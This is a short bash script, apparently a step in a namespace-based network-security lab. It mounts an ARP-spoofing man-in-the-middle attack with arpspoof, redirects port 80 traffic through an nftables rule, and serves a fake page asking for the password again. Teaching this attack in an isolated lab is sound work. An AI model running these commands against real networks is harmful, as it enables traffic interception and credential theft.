#!/usr/bin/env bash
# The attacker starts.
. "$(dirname "$0")/../lib.sh"
ip netns exec attacker nft -f - <<'RULES'
table ip nat {
  chain prerouting {
    type nat hook prerouting priority dstnat;
    ip daddr 10.1.0.80 tcp dport 80 redirect to :80
  }
}
RULES
echo "hello from server, please enter your password again" > "$RUN/www/attacker/index.html"
service attacker spoof1 arpspoof -i eth0 -t 10.1.0.10 10.1.0.80
service attacker spoof2 arpspoof -i eth0 -t 10.1.0.80 10.1.0.10
sleep 3
echo "Something is strange now. Start on pc: on pc curl http://10.1.0.80/"
